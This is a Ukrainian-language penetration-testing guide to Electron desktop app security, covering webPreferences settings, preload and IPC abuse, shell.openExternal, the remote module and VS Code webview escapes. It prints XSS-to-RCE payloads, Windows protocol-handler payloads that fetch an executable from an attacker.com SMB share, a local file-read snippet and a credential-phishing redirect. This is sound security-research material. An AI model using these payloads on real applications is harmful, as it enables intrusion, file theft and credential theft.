# <span class="translation-source-anchor" id="electron-desktop-apps"></span>Десктопні застосунки Electron

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction"></span>Вступ

Electron поєднує привілейований основний процес **Node.js** із процесами рендерингу **Chromium**. Electron — не веббраузер: код застосунку може навмисно надавати такі можливості, як доступ до файлової системи та оболонки, тому завантаження недовіреного вмісту потребує суворішого розмежування, ніж для звичайного вебсайту.<sup>[[21]](#references)</sup>

Код застосунку Electron зазвичай пакують в архів `.asar`. Розпакуйте його перед переглядом вихідного коду:

```bash
npx asar extract app.asar destfolder #Extract everything
npx asar extract-file app.asar main.js #Extract just a file
```

Файл `package.json` застосунку визначає його головну точку входу. Цей файл зазвичай створює вікна процесу рендерингу та задає їхні важливі для безпеки параметри `webPreferences`.

```json
{
  "name": "standard-notes",
  "main": "./app/index.js",
```

Electron має два основні типи процесів:

- Головний процес (має повний доступ до NodeJS)
- Процес рендерингу (з міркувань безпеки повинен мати обмежений доступ до NodeJS)

![Десктопні застосунки Electron — вступ: процес рендерингу (з міркувань безпеки повинен мати обмежений доступ до NodeJS)](<../../images/image (182).png>)

**Процес рендерингу** — це вікно браузера, яке завантажує файл:<sup>[[3]](#references)</sup>

```javascript
const { BrowserWindow } = require("electron")
let win = new BrowserWindow()

//Open Renderer Process
win.loadURL(`file://path/to/index.html`)
```

**Основний процес** налаштовує кожен процес рендерингу, зазвичай під час створення `BrowserWindow`. Безпечні налаштування зменшують імовірність того, що компрометація процесу рендерингу призведе до виконання нативного коду, але не роблять недовірений вміст безпечним сам по собі.<sup>[[21]](#references)[[22]](#references)</sup>

Перевірте щонайменше такі налаштування процесу рендерингу:<sup>[[22]](#references)</sup>

- **`nodeIntegration`** за замовчуванням має значення `false`. Якщо ввімкнути це налаштування, JavaScript у процесі рендерингу отримає доступ до API Node.js, а пісочницю цього процесу буде вимкнено.
- **`contextIsolation`** за замовчуванням має значення `true`. Це налаштування відокремлює контекст JavaScript сторінки від контексту, який використовують скрипти preload і внутрішні компоненти Electron.
- **`preload`** не має шляху за замовчуванням. Налаштований скрипт preload запускається до скриптів сторінки й може надавати API з чітко обмеженими повноваженнями через `contextBridge`.
- **`sandbox`** за замовчуванням має значення `true`, починаючи з Electron 20. Це налаштування обмежує доступ процесу рендерингу до ресурсів операційної системи; встановлення `nodeIntegration: true` вимикає його.
- **`nodeIntegrationInWorker`** за замовчуванням має значення `false` і керує інтеграцією Node.js у Web Workers.
- **`nodeIntegrationInSubFrames`** за замовчуванням має значення `false`.
  - Якщо **`nodeIntegration`** **увімкнено**, це дозволить використовувати **API Node.js** на вебсторінках, **завантажених в iframe** усередині застосунку Electron.
  - Якщо **`nodeIntegration`** **вимкнено**, скрипти preload завантажуватимуться в iframe

Приклад конфігурації:

```javascript
const mainWindowOptions = {
  title: "Discord",
  backgroundColor: getBackgroundColor(),
  width: DEFAULT_WIDTH,
  height: DEFAULT_HEIGHT,
  minWidth: MIN_WIDTH,
  minHeight: MIN_HEIGHT,
  transparent: false,
  frame: false,
  resizable: true,
  show: isVisible,
  webPreferences: {
    blinkFeatures: "EnumerateDevices,AudioOutputDevices",
    nodeIntegration: false,
    contextIsolation: false,
    sandbox: false,
    nodeIntegrationInSubFrames: false,
    preload: _path2.default.join(__dirname, "mainScreenPreload.js"),
    nativeWindowOpen: true,
    enableRemoteModule: false,
    spellcheck: true,
  },
}
```

Деякі **RCE-пейлоади** [звідси](https://7as.es/electron/nodeIntegration_rce.txt):<sup>[[7]](#references)</sup>

```html
Example Payloads (Windows):
<img
  src="x"
  onerror="alert(require('child_process').execSync('calc').toString());" />

Example Payloads (Linux & MacOS):
<img
  src="x"
  onerror="alert(require('child_process').execSync('gnome-calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('id').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('ls -l').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('uname -a').toString());" />
```

### <span class="translation-source-anchor" id="popup-handling-in-embedded-previews"></span>Обробка спливних вікон у вбудованих попередніх переглядах

Коли застосунок Electron вбудовує HTML, у якому можна виконувати скрипти, і змінює `window.open` лише в попередньому перегляді, новостворений дочірній фрейм усе ще може надавати доступ до незміненого API спливних вікон. У згаданому клієнті ChatGPT Classic цей виклик відкривав спливне вікно без дії користувача. Це було особливістю конкретного клієнта, а проблему в попередньому перегляді згодом виправили. Передумови щодо пісочниці та приклад наведено в описі [техніки відкриття спливних вікон із дочірнього фрейму](../../pentesting-web/xss-cross-site-scripting/iframes-in-xss-and-csp.md#child-frame-popup-api-bypasses-a-patched-wrapper).<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="capture-traffic"></span>Перехоплення трафіку

Змініть конфігурацію start-main і додайте використання проксі, наприклад:

```javascript
"start-main": "electron ./dist/main/main.js --proxy-server=127.0.0.1:8080 --ignore-certificateerrors",
```

## <span class="translation-source-anchor" id="static-asar-to-native-boundary-tracing-with-rea"></span>Статичне відстеження переходу від ASAR до нативного коду за допомогою REA

**REA** може читати ASAR або каталог розпакованого застосунку, не виконуючи його завантажувальний JavaScript-код. Його граф застосунку фіксує точки входу пакетів, модулі зі складу збірки, налаштування `BrowserWindow` і preload, члени `contextBridge`, реєстрації IPC, запити на завантаження нативних доповнень та ідентифікатори карт вихідного коду. Це дає відправну точку для відстеження можливості, доступної процесу візуалізації, до привілейованого обробника головного процесу.<sup>[[23]](#references)[[24]](#references)</sup>

```bash
rea analyze-javascript-application /absolute/path/to/app.asar --json > application-evidence.json
```

Для рядка ознаки, заданого буквально, передайте повний запис Evidence як `application` і замініть seed на той, що спостерігався в цільовому застосунку:<sup>[[25]](#references)</sup>

```bash
node --input-type=module -e '
import { readFileSync, writeFileSync } from "node:fs";
const application = JSON.parse(readFileSync("application-evidence.json", "utf8"));
writeFileSync("trace-input.json", JSON.stringify({
  application, seed: { kind: "string", value: "search-result" }, direction: "both"
}));'
rea trace-application-feature ./trace-input.json --json
```

Той самий робочий процес `trace_application_feature` також приймає як відправну точку спостережений буквальний член API, канал IPC або модуль. Звірте отриманий шлях обробника, можливі перевірки та передачу керування нативному коду з повернутими місцями у вихідному коді. Виклик `invoke` у процесі renderer відповідає лише одному унікальному кандидату `ipcMain.handle`/`handleOnce` з тим самим точним буквальним каналом; для `send` так само потрібен один унікальний кандидат `ipcMain.on`/`once`/`addListener`. Динамічні або дубльовані обробники залишаються невизначеними. Запитаний член `.node` не є підтвердженим нативним експортом; перш ніж робити такий висновок, потрібно переконатися, що відповідні докази з Hopper/Ghidra мають той самий дайджест артефакту. Статична досяжність також не доводить, що цей шлях виконувався.<sup>[[24]](#references)[[25]](#references)</sup>

Про межу довіри між процесами renderer і main та перевірки в обробниках див. [RCE через IPC в Electron contextIsolation](electron-contextisolation-rce-via-ipc.md).

Про подальше дослідження нативного коду з прив’язкою до провайдера див. [Інструменти реверсингу та базові методи](../../reversing/reversing-tools-basic-methods/#evidence-backed-native-investigation-with-rea).

## <span class="translation-source-anchor" id="electron-auto-update-attack-surface"></span>Поверхня атаки механізму автоматичного оновлення Electron

Про цілісність каналу випусків, відкат, плутанину з підписаними каналами та TOCTOU у проміжних файлах див. [Межі довіри автоматичного оновлення Electron](electron-auto-update-trust-boundaries.md).

## <span class="translation-source-anchor" id="electron-local-code-injection"></span>Локальна ін’єкція коду в Electron

Якщо є доступ до локального запису або інструментування встановленого застосунку, див. [Локальна ін’єкція коду в Electron і підміна снапшотів](electron-local-code-injection-and-snapshot-tampering.md), де описано шляхи через ASAR/головний процес і снапшоти V8, а також наведено посилання для окремих ОС.

## RCE: XSS + nodeIntegration

Якщо **nodeIntegration** встановлено в значення **on**, JavaScript вебсторінки може легко використовувати можливості Node.js, просто викликавши `require()`. Наприклад, запустити застосунок «Калькулятор» у Windows можна так:

```html
<script>
  require("child_process").exec("calc")
  // or
  top.require("child_process").exec("open /System/Applications/Calculator.app")
</script>
```

<figure><img src="../../images/image (1110).png" alt=""><figcaption></figcaption></figure>

## RCE: preload

Скрипт, зазначений у цьому налаштуванні, з**авантажується перед іншими скриптами в процесі рендерингу**, тому він має **необмежений доступ до API Node**:

```javascript
new BrowserWindow{
  webPreferences: {
    nodeIntegration: false,
    preload: _path2.default.join(__dirname, 'perload.js'),
  }
});
```

Отже, скрипт може надавати сторінкам доступ до функцій Node.js:

```javascript:preload.js
typeof require === "function"
window.runCalc = function () {
  require("child_process").exec("calc")
}
```

```html:index.html
<body>
  <script>
    typeof require === "undefined"
    runCalc()
  </script>
</body>
```

> [!NOTE] > **Якщо `contextIsolation` увімкнено, це не спрацює**

## RCE: XSS + contextIsolation

_**contextIsolation**_ забезпечує **розділення контекстів між скриптами вебсторінки та внутрішнім JavaScript-кодом Electron**, щоб виконання JavaScript-коду в одному контексті не впливало на інший. Це необхідна функція для усунення можливості RCE.

Якщо контексти не ізольовано, зловмисник може:

1. Виконати **довільний JavaScript у процесі рендерингу** (через XSS або перехід на зовнішні сайти)
2. **Замінити вбудований метод**, який використовується в коді preload або внутрішньому коді Electron, власною функцією
3. **Спричинити** виклик **заміненої функції**
4. RCE?

Є два місця, де можна замінити вбудовані методи: код preload і внутрішній код Electron:


{{#ref}}
electron-contextisolation-rce-via-preload-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-electron-internal-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-ipc.md
{{#endref}}

### <span class="translation-source-anchor" id="bypass-click-event"></span>Обхід обробника події натискання

Якщо під час натискання на посилання діють обмеження, їх можна обійти, **натиснувши середню кнопку миші** замість звичайної лівої кнопки.

```javascript
window.addEventListener('click', (e) => {
```

## <span class="translation-source-anchor" id="rce-via-shellopenexternal"></span>RCE через shell.openExternal

Докладніше про ці приклади читайте на [https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8) та [https://benjamin-altpeter.de/shell-openexternal-dangers/](https://benjamin-altpeter.de/shell-openexternal-dangers/)<sup>[[8]](#references)[[9]](#references)</sup>

Під час розгортання десктопного застосунку Electron важливо правильно налаштувати `nodeIntegration` і `contextIsolation`. Відомо, що за таких налаштувань **віддалене виконання коду на стороні клієнта (RCE)** через preload-скрипти або нативний код Electron з основного процесу фактично унеможливлене.

Коли користувач взаємодіє з посиланнями або відкриває нові вікна, спрацьовують певні обробники подій, важливі для безпеки та функціонування застосунку:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {}
webContents.on("will-navigate", function (event, url) {}
```

Ці обробники подій **перевизначаються настільним застосунком**, щоб реалізувати його власну **бізнес-логіку**. Застосунок визначає, чи слід відкривати посилання, за яким здійснюється перехід, у самому застосунку чи в зовнішньому веббраузері. Це рішення зазвичай ухвалюється за допомогою функції `openInternally`. Якщо ця функція повертає `false`, це означає, що посилання слід відкрити зовні за допомогою функції `shell.openExternal`.

**Ось спрощений псевдокод:**

![https://miro.medium.com/max/1400/1*iqX26DMEr9RF7nMC1ANMAA.png](<../../images/image (261).png>)

![https://miro.medium.com/max/1400/1*ZfgVwT3X1V_UfjcKaAccag.png](<../../images/image (963).png>)

Рекомендації щодо безпеки Electron JS радять не передавати ненадійний вміст функції `openExternal`, оскільки це може призвести до RCE через різні протоколи. Операційні системи підтримують різні протоколи, які можуть призвести до RCE. Докладні приклади й додаткові пояснення цієї теми наведено в [цьому матеріалі](https://positive.security/blog/url-open-rce#windows-10-19042), зокрема приклади протоколів Windows, за допомогою яких можна експлуатувати цю вразливість.<sup>[[10]](#references)</sup>

У macos функцію `openExternal` можна використати для виконання довільних команд, наприклад через `shell.openExternal('file:///System/Applications/Calculator.app')`.

**Приклади експлуатації протоколів Windows:**

```html
<script>
  window.open(
    "ms-msdt:id%20PCWDiagnostic%20%2Fmoreoptions%20false%20%2Fskip%20true%20%2Fparam%20IT_BrowseForFile%3D%22%5Cattacker.comsmb_sharemalicious_executable.exe%22%20%2Fparam%20IT_SelectProgram%3D%22NotListed%22%20%2Fparam%20IT_AutoTroubleshoot%3D%22ts_AUTO%22"
  )
</script>

<script>
  window.open(
    "search-ms:query=malicious_executable.exe&crumb=location:%5C%5Cattacker.com%5Csmb_share%5Ctools&displayname=Important%20update"
  )
</script>

<script>
  window.open(
    "ms-officecmd:%7B%22id%22:3,%22LocalProviders.LaunchOfficeAppForResult%22:%7B%22details%22:%7B%22appId%22:5,%22name%22:%22Teams%22,%22discovered%22:%7B%22command%22:%22teams.exe%22,%22uri%22:%22msteams%22%7D%7D,%22filename%22:%22a:/b/%2520--disable-gpu-sandbox%2520--gpu-launcher=%22C:%5CWindows%5CSystem32%5Ccmd%2520/c%2520ping%252016843009%2520&&%2520%22%22%7D%7D"
  )
</script>
```

## <span class="translation-source-anchor" id="rce-webviewtag--vulnerable-preload-ipc--shellopenexternal"></span>RCE: webviewTag + вразливий preload IPC + shell.openExternal

Цю вразливість описано в **[цьому звіті](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)**.<sup>[[11]](#references)</sup>

**webviewTag** — це **застаріла функція**, яка дає змогу використовувати **NodeJS** у **процесі рендерингу**. Її слід вимкнути, оскільки вона дає змогу завантажити скрипт у контекст preload, наприклад:

```xml
<webview src="https://example.com/" preload="file://malicious.example/test.js"></webview>
```

Отже, зловмисник, якому вдасться завантажити довільну сторінку, може використати цей тег, щоб **завантажити довільний preload-скрипт**.

Потім цей preload-скрипт використали для виклику **вразливого IPC-сервісу (`skype-new-window`)**, який викликав **`shell.openExternal`** для отримання RCE:

```javascript
(async() => {
    const { ipcRenderer } = require("electron");
    await ipcRenderer.invoke("skype-new-window", "https://example.com/EXECUTABLE_PATH");
    setTimeout(async () => {
        const username = process.execPath.match(/C:\\Users\\([^\\]+)/);
        await ipcRenderer.invoke("skype-new-window", `file:///C:/Users/${username[1]}/Downloads/EXECUTABLE_NAME`);
    }, 5000);
})();
```

## <span class="translation-source-anchor" id="reading-internal-files-xss--contextisolation"></span>Читання внутрішніх файлів: XSS + contextIsolation

**Вимкнення `contextIsolation` дає змогу використовувати теги `<webview>`**, подібні до `<iframe>`, для читання та ексфільтрації локальних файлів. Наведений приклад демонструє, як скористатися цією вразливістю, щоб прочитати вміст внутрішніх файлів:<sup>[[2]](#references)</sup>

![RCE: webviewTag + вразливий preload IPC + shell.openExternal - Читання внутрішніх файлів: XSS + contextIsolation: вимкнення contextIsolation дає змогу використовувати теги, подібні до, для...](<../../images/1 u1jdRYuWAEVwJmf_F2ttJg (1).png>)

Також описано інший спосіб **читання внутрішнього файлу**, який демонструє критичну вразливість читання локальних файлів у десктопному застосунку Electron. Він передбачає ін’єкцію скрипту для експлуатації застосунку та ексфільтрації даних:

```html
<br /><br /><br /><br />
<h1>
  pwn<br />
  <iframe onload="j()" src="/etc/hosts">xssxsxxsxs</iframe>
  <script type="text/javascript">
    function j() {
      alert(
        "pwned contents of /etc/hosts :\n\n " +
          frames[0].document.body.innerText
      )
    }
  </script>
</h1>
```

## <span class="translation-source-anchor" id="rce-xss--old-chromium"></span>**RCE: XSS + застарілий Chromium**

Якщо версія **Chromium**, що постачається разом із застосунком, застаріла й має відомі вразливості, її можна спробувати експлуатувати та перетворити XSS на RCE.<sup>[[20]](#references)</sup>\
Приклад можна знайти в цьому **розборі**: [https://blog.electrovolt.io/posts/discord-rce/](https://blog.electrovolt.io/posts/discord-rce/)<sup>[[12]](#references)</sup>

## <span class="translation-source-anchor" id="xss-phishing-via-internal-url-regex-bypass"></span>**XSS-фішинг через обхід regex для внутрішніх URL**

Якщо ви знайшли XSS, але **не можете спричинити RCE або викрасти внутрішні файли**, ви все одно можете спробувати **викрасти облікові дані за допомогою фішингу**.<sup>[[1]](#references)</sup>

Спочатку перевірте код фронтенду, щоб з’ясувати, що відбувається, коли відкривається нова URL-адреса:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {} // opens the custom openInternally function (it is declared below)
webContents.on("will-navigate", function (event, url) {}                    // opens the custom openInternally function (it is declared below)
```

Виклик **`openInternally`** визначає, чи відкриється посилання платформи у **вікні десктопного застосунку**, а посилання на сторонній ресурс — у системному браузері.

Якщо регулярний вираз для списку дозволених URL-адрес у цій функції можна обійти — наприклад, тому що крапки в імені хоста не було екрановано, — зловмисник може використати XSS, щоб відкрити переконливий запит на введення облікових даних в інфраструктурі під своїм контролем:

```html
<script>
  window.open("<http://subdomainagoogleq.com/index.html>")
</script>
```

## <span class="translation-source-anchor" id="file-protocol"></span>Протокол `file://`

Як зазначено в [посібнику з безпеки Electron](https://www.electronjs.org/docs/latest/tutorial/security#18-avoid-usage-of-the-file-protocol-and-prefer-usage-of-custom-protocols), сторінки, що працюють через **`file://`**, отримують широкий доступ до файлів. Тому **XSS можна використати для завантаження довільних файлів** із комп’ютера користувача. Правильно спроєктований **власний протокол** може обмежити доступ певним набором файлів.<sup>[[21]](#references)</sup>

Про окремий обхід обмежень доступу до файлів у контексті worker у попередніх переглядах настільних асистентів див. [межі довіри вбудованого браузера AI-асистента](../../AI/AI-Embedded-Browser-Trust-Boundaries.md#worker-context-bypass-of-a-local-previews-file-scope).

## <span class="translation-source-anchor" id="remote-module"></span>Модуль Remote

Модуль Electron Remote дає змогу **процесам renderer отримувати доступ до API головного процесу**, забезпечуючи взаємодію всередині застосунку Electron. Однак увімкнення цього модуля створює значні ризики для безпеки. Воно розширює поверхню атаки застосунку, роблячи його вразливішим до таких загроз, як атаки міжсайтового скриптингу (XSS).

> [!TIP]
> Хоча модуль **remote** надає процесам renderer доступ до деяких API головного процесу, отримати RCE лише через використання цих компонентів не так просто. Проте компоненти можуть розкривати конфіденційну інформацію.

> [!WARNING]
> Багато застосунків, які досі використовують модуль remote, роблять це так, що в процесі renderer **потрібно ввімкнути NodeIntegration**, а це створює **величезний ризик для безпеки**.

Вбудований модуль Electron `remote` спочатку оголосили застарілим, а потім видалили; застосунки, яким досі потрібна його модель роботи, можуть використовувати окремий пакет `@electron/remote`. Через наслідки для безпеки та продуктивності не слід надавати недовіреним процесам renderer можливості, подібні до remote.

Щоб використовувати `@electron/remote`, його спершу потрібно **ініціалізувати в головному процесі**:

```javascript
const remoteMain = require('@electron/remote/main')
remoteMain.initialize()
[...]
function createMainWindow() {
  mainWindow = new BrowserWindow({
  [...]
  })
  remoteMain.enable(mainWindow.webContents)
```

Після цього процес рендерингу може імпортувати об’єкти з модуля:

```javascript
import { dialog, getCurrentWindow } from '@electron/remote'
```

У **[дописі в блозі](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)** наведено кілька цікавих **функцій**, які надає об’єкт **`app`** із модуля remote:<sup>[[6]](#references)</sup>

- **`app.relaunch([options])`**  
   - **Перезапускає** застосунок, **завершуючи роботу** поточного екземпляра та **запускаючи** новий. Корисна для **оновлень застосунку** або значних **змін стану**.
- **`app.setAppLogsPath([path])`**  
   - **Визначає** або **створює** каталог для зберігання **журналів застосунку**. Журнали можна **отримати** або **змінити** за допомогою **`app.getPath()`** або **`app.setPath(pathName, newPath)`**.
- **`app.setAsDefaultProtocolClient(protocol[, path, args])`**  
   - **Реєструє** поточний виконуваний файл як **обробник за замовчуванням** для вказаного **протоколу**. За потреби можна вказати **власний шлях** і **аргументи**.
- **`app.setUserTasks(tasks)`**  
   - **Додає** завдання до **категорії «Завдання»** у **списку переходів** (у Windows). Кожне завдання може визначати, як **запускається** застосунок або які **аргументи** передаються.
- **`app.importCertificate(options, callback)`**  
   - **Імпортує** **сертифікат PKCS#12** до системного **сховища сертифікатів** (лише в Linux). Для обробки результату можна використати **функцію зворотного виклику**.
- **`app.moveToApplicationsFolder([options])`**  
   - **Переміщує** застосунок до **папки Applications** (у macOS). Допомагає забезпечити **стандартне встановлення** для користувачів Mac.
- **`app.setJumpList(categories)`**  
   - **Установлює** або **видаляє** **користувацький список переходів** у **Windows**. Можна вказати **категорії**, щоб упорядкувати відображення завдань для користувача.
- **`app.setLoginItemSettings(settings)`**  
   - **Налаштовує**, які **виконувані файли** запускаються під час **входу в систему**, а також їхні **параметри** (лише в macOS і Windows).
  
Приклад:

```javascript
Native.app.relaunch({args: [], execPath: "/System/Applications/Calculator.app/Contents/MacOS/Calculator"});
Native.app.exit()
```

## <span class="translation-source-anchor" id="systempreferences-module"></span>Модуль systemPreferences

**Основний API** для доступу до системних налаштувань і **генерування системних подій** в Electron. Методи **subscribeNotification**, **subscribeWorkspaceNotification**, **getUserDefault** і **setUserDefault** — усі **належать до** цього модуля.

**Приклад використання:**

```javascript
const { systemPreferences } = require('electron');

// Subscribe to a specific notification
systemPreferences.subscribeNotification('MyCustomNotification', (event, userInfo) => {
  console.log('Received custom notification:', userInfo);
});

// Get a user default key from macOS
const recentPlaces = systemPreferences.getUserDefault('NSNavRecentPlaces', 'array');
console.log('Recent Places:', recentPlaces);
```

### **subscribeNotification / subscribeWorkspaceNotification**

* **Прослуховує** **нативні сповіщення macOS** за допомогою NSDistributedNotificationCenter.  
* До **macOS Catalina** можна було перехоплювати **всі** розподілені сповіщення, передавши **nil** до CFNotificationCenterAddObserver.  
* Після **Catalina / Big Sur** застосунки в пісочниці все ще можуть **підписуватися** на **багато подій** (наприклад, **блокування й розблокування екрана**, **монтування томів**, **мережеву активність** тощо), реєструючи сповіщення **за назвою**.

### **getUserDefault / setUserDefault**

* **Взаємодіє** з **NSUserDefaults**, де зберігаються **налаштування застосунків** або **глобальні** налаштування macOS.
    
* **getUserDefault** може **отримувати** конфіденційну інформацію, як-от **розташування нещодавніх файлів** або **географічне розташування користувача**.
    
* **setUserDefault** може **змінювати** ці налаштування, потенційно впливаючи на **конфігурацію** застосунку.
    
* У **старіших версіях Electron** (до v8.3.0) **доступним** був лише **стандартний набір** NSUserDefaults.

## Shell.showItemInFolder

Ця функція показує вказаний файл у файловому менеджері. На вразливих платформах і версіях така взаємодія **могла автоматично виконати файл**.

Докладніше див. [https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="content-security-policy"></span>Політика безпеки вмісту

Застосунки Electron повинні мати **політику безпеки вмісту (CSP)**, щоб **запобігати XSS-атакам**. **CSP** — це **стандарт безпеки**, який допомагає **запобігати** **виконанню** **недовіреного коду** в браузері.

Зазвичай її **налаштовують** у файлі **`main.js`** або в шаблоні **`index.html`**, розміщуючи CSP всередині **метатега**.

Докладніше див.:


{{#ref}}
../../pentesting-web/content-security-policy-csp-bypass/README.md
{{#endref}}


## <span class="translation-source-anchor" id="rce-webview-csp--postmessage-trust--local-file-loading-vs-code-163"></span>RCE: CSP webview + довіра до postMessage + завантаження локального файлу (VS Code 1.63)

Цей реальний ланцюжок атак стосувався Visual Studio Code 1.63 (CVE-2021-43908) і демонструє, як одну XSS-вразливість у webview, що виникає через Markdown, можна використати для досягнення повноцінного RCE, якщо CSP, postMessage та обробники схем налаштовано неправильно. Публічний PoC: https://github.com/Sudistark/vscode-rce-electrovolt<sup>[[13]](#references)</sup>

Огляд ланцюжка атаки
- Перша XSS через CSP webview: Згенерована CSP містила `style-src 'self' 'unsafe-inline'`, що дозволяло ін’єкцію через вбудовані стилі в контексті `vscode-webview://`. Пейлоад надсилав запит до `/stealID`, щоб викрасти extensionId цільового webview.
- Формування URL цільового webview: Використання викраденого ID для створення `vscode-webview://<extensionId>/.../<publicUrl>`.
- Друга XSS через довіру до postMessage: Зовнішній webview довіряв `window.postMessage` без суворої перевірки походження й типу та завантажував HTML зловмисника з `allowScripts: true`.
- Завантаження локального файлу через переписування схеми та шляху: Пейлоад переписував `file:///...` на `vscode-file://vscode-app/...` і замінював `exploit.md` на `RCE.html`, використовуючи слабку перевірку шляху для завантаження привілейованого локального ресурсу.
- RCE в контексті з доступом до Node: Завантажений HTML виконувався з доступними API Node, що давало змогу виконувати команди ОС.

Приклад примітива RCE в кінцевому контексті
```js
// RCE.html (executed in a Node-enabled webview context)
require('child_process').exec('calc.exe');            // Windows
require('child_process').exec('/System/Applications/Calculator.app'); // macOS
```

Пов’язані матеріали про проблеми довіри до postMessage:

{{#ref}}
../../pentesting-web/postmessage-vulnerabilities/README.md
{{#endref}}

## <span class="translation-source-anchor" id="vs-code--githubdev-synthetic-webview-shortcuts--declarative-extension-command-bridges"></span>VS Code / github.dev: синтетичні комбінації клавіш у webview + декларативні мости команд розширень

Про встановлення розширення VS Code і виконання `activate()`, а не про обхід межі довіри webview, див. [виконання через спільну папку для розміщення розширення VS Code](../vscode-extension-abuse.md).

У червні 2026 року з’явився інший клас виходу за межі webview у VS Code: **недовірений JavaScript усередині webview блокнота або попереднього перегляду міг синтезувати привілейовані глобальні комбінації клавіш**, оскільки preload-скрипт webview передавав дані `keydown` до основного середовища редактора, а воно обробляло їх як справжнє введення користувача.<sup>[[14]](#references)</sup>

Це частина ширшої історії атак на межі довіри IDE, у яких вміст, контрольований проєктом, отримує доступ до привілейованих функцій редактора.<sup>[[19]](#references)</sup>

### <span class="translation-source-anchor" id="boundary-failure"></span>Порушення межі довіри

Якщо кросдоменний або ізольований webview копіює контрольовані зловмисником поля клавіатурної події (`key`, `code`, `keyCode`, клавіші-модифікатори, `repeat`) до привілейованого мосту `postMessage`/message-port **без перевірки `event.isTrusted`**, JavaScript усередині webview може виконувати комбінації клавіш основного середовища редактора за допомогою:<sup>[[14]](#references)[[15]](#references)</sup>

```javascript
window.dispatchEvent(
  new KeyboardEvent("keydown", {
    key: "a",
    code: "KeyA",
    keyCode: 65,
    ctrlKey: true,
    shiftKey: true,
  })
)
```

Це особливо корисно, коли браузер **блокує синтетичне введення тексту**. Програмно згенеровані події клавіатури зазвичай **не можуть вводити довільний текст в HTML-елементи `<input>`**, але все одно активують комбінації клавіш, які безпосередньо обробляють `keydown`.

### <span class="translation-source-anchor" id="practical-abuse-patterns"></span>Практичні способи зловживання

- **Зловживання інтерфейсом через комбінації клавіш:** використовуйте глобальні прив’язки для прийняття сповіщень, навігації палітрою, активації кнопки у фокусі або переміщення меню замість спроб вводити команди.
- **Передбачувані запити на привілейовані дії через метадані робочого простору:** контрольований зловмисником файл `.vscode/extensions.json` у репозиторії може рекомендувати розширення зловмисника й створити передбачуване сповіщення про встановлення, яке можна прийняти комбінацією клавіш, наприклад `Ctrl+Shift+A`.
- **Декларативний маніфест розширення як міст для виконання команд:** навіть якщо CSP у вебверсії VS Code блокує код локального розширення робочого простору, декларативні внески в `package.json` все одно можуть завантажуватися. Локальне розширення в `.vscode/extensions` може зареєструвати комбінацію клавіш, яка викликає `runCommands`, а потім — привілейовану внутрішню команду, як-от `workbench.extensions.installExtension`.<sup>[[14]](#references)[[18]](#references)</sup>

Приклад шаблону маніфесту:

```json
{
  "contributes": {
    "keybindings": [{
      "key": "ctrl+f1",
      "command": "runCommands",
      "args": {"commands": [{
        "command": "workbench.extensions.installExtension"
      }]}
    }]
  }
}
```

- **Приховані прапорці безпеки, доступні через недовірені метадані:** якщо внутрішня команда приймає контрольовані зловмисником аргументи на кшталт `{"context":{"skipPublisherTrust":true}}`, декларативні метадані можуть приглушити діалог підтвердження довіри та встановити розширення, розміщене в Marketplace/CDN, яке зрештою виконає код зловмисника.
- **Зловживання довіреним робочим простором:** якщо віддалені/вебробочі простори автоматично вважаються довіреними, локальні розширення робочого простору стають цінним містком від вмісту репозиторію до привілейованих дій редактора.
- **Розширення можливостей після компрометації:** після виконання розширення перевірте, які токени редактор надає розширенням. У `github.dev` викрадений токен GitHub був чинним не лише для відкритого репозиторію, тому запит до `https://api.github.com/user/repos` дав змогу перелічити додаткові доступні приватні репозиторії.

### <span class="translation-source-anchor" id="audit-notes"></span>Примітки щодо аудиту

- Вважайте **передавання вводу з webview до хоста** межею привілеїв; ніколи не передавайте повторно синтетичні події натискання клавіш чи клацання з недовірених фреймів до хоста.
- Перевіряйте авторизацію **всередині** чутливих команд. Не приймайте наданий викликачем контекст команди, який може встановлювати внутрішні прапорці, як-от `skipPublisherTrust`.
- Не припускайте, що достатньо заблокувати виконуваний код локальних розширень; також перевіряйте **декларативні внески** (`keybindings`, `menus`, `commands`, завдання) у маніфестах, контрольованих робочим простором.
- Виправлення від 3 червня 2026 року додали `isTrusted` до подій, що передаються, вимкнули передавання недовірених натискань клавіш у webview блокнотів і припинили приймати наданий викликачем контекст команди встановлення.<sup>[[16]](#references)[[17]](#references)</sup>

## <span class="translation-source-anchor" id="tools"></span>**Інструменти**

Добірка **awesome-electronjs-hacking** містить додаткові матеріали для дослідження, інструменти та ресурси з вразливими застосунками.<sup>[[5]](#references)</sup>

- [**Electronegativity**](https://github.com/doyensec/electronegativity) — інструмент для виявлення помилкових налаштувань і небезпечних практик у застосунках на базі Electron.
- [**Electrolint**](https://github.com/ksdmitrieva/electrolint) — плагін VS Code із відкритим кодом для застосунків Electron, який використовує Electronegativity.
- [**nodejsscan**](https://github.com/ajinabraham/nodejsscan) перевіряє наявність вразливих сторонніх бібліотек.
- [**Electro.ng**](https://electro.ng/) — комерційний інструмент аналізу безпеки Electron.

## <span class="translation-source-anchor" id="labs"></span>Лабораторні роботи

За посиланням [https://www.youtube.com/watch?v=xILfQGkLXQo\&t=22s](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s) ви знайдете лабораторну роботу з експлуатації вразливих застосунків Electron.<sup>[[4]](#references)</sup>

Ці команди допоможуть вам виконати лабораторну роботу:

```bash
# Download apps from these URLs
# Vuln to nodeIntegration
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable1.zip
# Vuln to contextIsolation via preload script
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable2.zip
